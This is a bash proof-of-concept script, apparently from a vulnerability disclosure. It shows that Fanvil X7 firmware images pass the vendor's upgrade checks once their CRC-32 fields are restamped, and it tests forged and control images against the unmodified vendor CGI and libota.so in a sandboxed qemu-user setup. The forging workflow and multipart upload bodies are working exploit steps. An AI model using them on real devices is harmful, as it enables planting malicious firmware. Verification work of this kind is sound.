#!/bin/bash
# Level-2 verification (qemu-user): the vendor ota-upgrade-cgi and the vendor libota.so CRC gates,
# run against the genuine image, an attacker-forged image and two stale-CRC controls.
# usage: run_qemu_user.sh <extracted rootfs> <vendor .z> <out dir>
# Everything is written below <out dir> (img/, fake/, build/, transcript.txt).
set -u
POC=$(cd "$(dirname "$0")" && pwd)
R=$(realpath "$1"); FW=$(realpath "$2"); OUT=$(realpath -m "$3")
mkdir -p "$OUT/img" "$OUT/fake" "$OUT/build"
export PYTHONDONTWRITEBYTECODE=1
T="$OUT/transcript.txt"
: > "$T"
say() { printf '%s\n' "$*" | tee -a "$T"; }

say "# Fanvil X7 B10-17 - qemu-user run of the vendor binaries (host $(uname -m), /usr/bin/qemu-arm, bwrap jail)"
say "# vendor .z     : $(basename "$FW")"
say "#                 sha256 $(sha256sum "$FW" | cut -c1-64)"
say "# libota.so     : sha256 $(sha256sum "$R/lib/libota.so" | cut -c1-64)"
say "# ota-upgrade-cgi: sha256 $(sha256sum "$R/webroot/cgi-bin/ota-upgrade-cgi" | cut -c1-64)"

say ""
say "## forge the image: marker into the unused tail of the rootfs payload, then restamp the CRC-32s"
python3 -I "$POC/zforge.py" forge "$FW" "$OUT/img/forged.z" | tee -a "$T"
say "vendor vs forged differ in $(cmp -l "$FW" "$OUT/img/forged.z" | wc -l) bytes: 4 (rootfs crc @0x74) + 4 (AppHdr crc @0xfc) + 22 (marker @0x277c550)"
python3 -I "$POC/zforge.py" inner "$FW" "$OUT/img/vendor_inner.bin" > /dev/null
python3 -I "$POC/zforge.py" inner "$OUT/img/forged.z" "$OUT/img/forged_inner.bin" > /dev/null
# control 1: forged payload, but the header CRCs of the genuine image are kept (attacker forgot the restamp)
python3 -I -c '
import sys
v = bytearray(open(sys.argv[1], "rb").read()); f = open(sys.argv[2], "rb").read()
v[0x277c550:0x277c550 + 22] = f[0x277c550:0x277c550 + 22]
assert v[:0x100] == open(sys.argv[1], "rb").read()[:0x100]
open(sys.argv[3], "wb").write(v)' "$FW" "$OUT/img/forged.z" "$OUT/img/forged_stale_hdr.z"
# control 2: genuine payload, but one header byte changed without restamping (build date 2020 -> 2021)
python3 -I -c '
import sys
d = bytearray(open(sys.argv[1], "rb").read()); assert d[0x90:0x94] == b"2020"; d[0x90:0x94] = b"2021"
open(sys.argv[2], "wb").write(d)' "$FW" "$OUT/img/hdr_tampered_stale.z"
python3 -I "$POC/zforge.py" inner "$OUT/img/hdr_tampered_stale.z" "$OUT/img/hdr_tampered_stale_inner.bin" > /dev/null
# control 3: genuine image whose ASCII product id is 6927 instead of 6926
python3 -I -c '
import sys
d = bytearray(open(sys.argv[1], "rb").read()); assert d[0x3c:0x40] == b"6926"; d[0x3c:0x40] = b"6927"
open(sys.argv[2], "wb").write(d)' "$FW" "$OUT/img/other_pid.z"

mkbody() { python3 -I -c '
import sys
img = open(sys.argv[1], "rb").read(); b = b"----B1017pocboundary"
pre = (b"--" + b + b"\r\nContent-Disposition: form-data; name=\"filename\"; filename=\"poc.z\"\r\n"
       + b"Content-Type: application/octet-stream\r\n\r\n")
open(sys.argv[2], "wb").write(pre + img + b"\r\n--" + b + b"--\r\n")' "$1" "$2"; }
for n in forged.z vendor_inner.bin forged_inner.bin hdr_tampered_stale_inner.bin; do
  [ -e "$OUT/img/$n" ] && mkbody "$OUT/img/$n" "$OUT/img/b_$n.body"
done
printf 'A%.0s' $(seq 1 300) > "$OUT/img/garbage.bin"; mkbody "$OUT/img/garbage.bin" "$OUT/img/b_garbage.body"

# lab partition table: what ota_flash_partition_get_table() fread()s from /dev/mtd0 (568 bytes)
python3 -I - "$OUT/fake/mtd0" <<'EOF'
import struct, sys
names = [(b'ctrl', 0x40000), (b'k0', 0x800000), (b'root0', 0x8000000), (b'k1', 0x800000), (b'root1', 0x8000000),
         (b'boot1', 0x100000), (b'boot2', 0x100000), (b'logo', 0x40000), (b'nvdata', 0x800000), (b'userdata', 0x800000)]
t = b''.join(struct.pack('<5I8s', 0, 0, 0, names[i][1] if i < len(names) else 0, i,
                         (names[i][0] if i < len(names) else b'').ljust(8, b'\0')) for i in range(20)) + b'\0' * 8
assert len(t) == 568
open(sys.argv[1], 'wb').write(t)
EOF

CGI='page=upgrade&action=submit'
NM='&name=not_match'
cgi() { # cgi <label> <body> <query> [extra bwrap args]
  local label=$1 body=$2 q=$3; shift 3
  local extra="$*"; extra=${extra//$OUT/<out>}
  say ""
  say "\$ qemu-arm -L <rootfs> webroot/cgi-bin/ota-upgrade-cgi < multipart($label)"
  say "# QUERY_STRING=$q  bwrap: ${extra:-no extra bind}"
  { "$POC/l2_cgi.sh" "$R" "$body" "$q" "$@" | tr -d '\r' | sed -e 's/Content-Type:text\/html;charset=iso-8859-1//' \
      -e 's/<h2 id=.heading.>//' -e 's#</h2>##' -e "s#$OUT#<out>#g" -e '/^$/d'; } 2>&1 | tee -a "$T"
}
say ""
say "## 1. the vendor CGI (unmodified) parsing uploads - no HTTP server involved, same code path as httpd :8080"
cgi garbage "$OUT/img/b_garbage.body" "$CGI$NM"
say "# note: PID 65656565 = four 'A'; the product-id compare runs only when the request says name=not_match"
python3 -I -c '
import sys
img = open(sys.argv[1], "rb").read(); b = b"----B1017pocboundary"
pre = b"--" + b + b"\r\nContent-Disposition: form-data; name=\"filename\"; filename=\"poc.z\"\r\nContent-Type: application/octet-stream\r\n\r\n"
open(sys.argv[2], "wb").write(pre + img + b"\r\n--" + b + b"--\r\n")' "$OUT/img/other_pid.z" "$OUT/img/b_other_pid.body"
cgi other_pid.z "$OUT/img/b_other_pid.body" "$CGI$NM"

say ""
say "## 2. lab partition table at /dev/mtd0: the chain reaches ota_ProgramApp() (AppHdr CRC-32, partition sizes)"
say "#    no flash on the host, so the run ends at the control block; QUERY_STRING=$CGI -> no PID compare"
TABLE=(--bind "$OUT/fake/mtd0" /dev/mtd0)
cgi vendor_inner.bin "$OUT/img/b_vendor_inner.bin.body" "$CGI" "${TABLE[@]}"
say "# note: header crc computed by libota 0xae975780 == stored field -> accepted; sizes fit k0/root0,"
say "#       next step would be the control block (needs flash)"
cgi forged_inner.bin "$OUT/img/b_forged_inner.bin.body" "$CGI" "${TABLE[@]}"
say "# note: ota_CrcAppHdr(hdr)=0x82e2433e == restamped header field -> the forged header is accepted"
cgi hdr_tampered_stale_inner.bin "$OUT/img/b_hdr_tampered_stale_inner.bin.body" "$CGI" "${TABLE[@]}"
say "# note: control - one AppHdr byte changed, CRC not restamped -> rejected by the vendor CRC compare"
say "#       (ota_ProgramApp, libota 0x4d74)"

say ""
say "## 3. the payload gate of ota_ProgramApp() (libota 0x4f98): vendor ota_isValidAppCrcs() on the real CRC functions"
clang --target=armv7-linux-gnueabihf -fuse-ld=lld -marm -nostdlib -fno-stack-protector -fno-builtin \
  -Wl,--hash-style=sysv -Wl,-z,norelro -Wl,--dynamic-linker=/lib/ld-linux.so.3 \
  "$POC/crc_gate.c" -o "$OUT/build/crc_gate" -L"$R/lib" -lota 2>&1 | tee -a "$T"
say "\$ qemu-arm -L <rootfs> crc_gate vendor.z forged.z forged_stale_hdr.z   # crc_gate.c linked against libota.so"
bwrap --unshare-pid --unshare-user --unshare-net --unshare-ipc --unshare-uts --die-with-parent --new-session \
  --ro-bind / / --dev /dev --tmpfs /tmp --proc /proc --chdir / --ro-bind "$R/etc" /etc \
  /usr/bin/qemu-arm -L "$R" "$OUT/build/crc_gate" "$FW" "$OUT/img/forged.z" "$OUT/img/forged_stale_hdr.z" 2>&1 \
  | sed -e "s#$(dirname "$FW")/##" -e "s#$OUT/img/##" | tee -a "$T"
say ""
say "# forged_stale_hdr.z = forged payload with the genuine header: the vendor gate rejects it only because the"
say "# CRC-32 values differ; recomputing them with zforge.py (forge) makes the identical payload 'accepted'."
